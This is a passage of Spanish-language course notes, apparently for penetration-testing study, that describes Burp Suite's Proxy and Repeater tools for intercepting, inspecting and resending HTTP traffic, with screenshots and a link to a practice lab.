  * Las cabeceras y el cuerpo de un mensaje pueden alterarse manual o automáticamente
* Rastrear (*crawl*) un sitio web de forma automática
* Realizar *fuzzing* sobre aplicaciones web con entradas válidas e inválidas para probar su comportamiento

![](assets/image-20220423101209401.png)

### Burp Suite - Herramientas

* **Proxy**: opera como un servidor *proxy* web que permite _ver, interceptar, inspeccionar y modificar el tráfico raw que circula en ambas direcciones_. Funciona junto con el navegador integrado de Burp (o con un navegador externo configurando el [certificado CA de Burp](https://portswigger.net/burp/documentation/desktop/external-browser-config/certificate) y una extensión como [FoxyProxy](https://addons.mozilla.org/it/firefox/addon/foxyproxy-standard/)).

![](assets/image-20220423102403009.png)

* Intercepta y modifica cabeceras en la pestaña _Raw_ o en la pestaña _Headers_ de la herramienta *Inspector*.

![](assets/image-20220423103354656.png)

* Incluso con la interceptación desactivada, Burp continúa recopilando información sobre el tráfico. Esto puede consultarse en las pestañas _**Proxy - History**_ o _**Target - Site Map**_.

![](assets/image-20220423103745939.png)

![](assets/image-20220423103834515.png)

* **Repeater**: se utiliza para manipular y reenviar manualmente mensajes HTTP y WebSocket en bruto (*raw*) con el fin de analizar la respuesta de la aplicación.
  * Ofrece resaltado de sintaxis, vistas de respuesta *raw* y renderizadas, e integración con el resto de herramientas de Burp.
  * También es posible hacer algo similar con `netcat` o `telnet`, pero sin estas ventajas.
  * El *Proxy* puede interceptar una petición y enviarla directamente a *Repeater* (**`CTRL+R`**):

![](assets/image-20220423111559091.png)

> [!tip] Nota clave
> Para una visión más completa de todas las herramientas de Burp Suite, consulta la documentación oficial [aquí](https://portswigger.net/burp/documentation/desktop/tools).

> [!example] Laboratorio de práctica
> Consulta el laboratorio [_Burp Suite Basics - Directory Enumeration_](../exam-preparation-labs/p.t.-prerequisites-labs/burp-suite-basics.md).

![Herramientas de Burp Suite - imagen por portswigger.net](assets/image-20220423105251006.png)

***
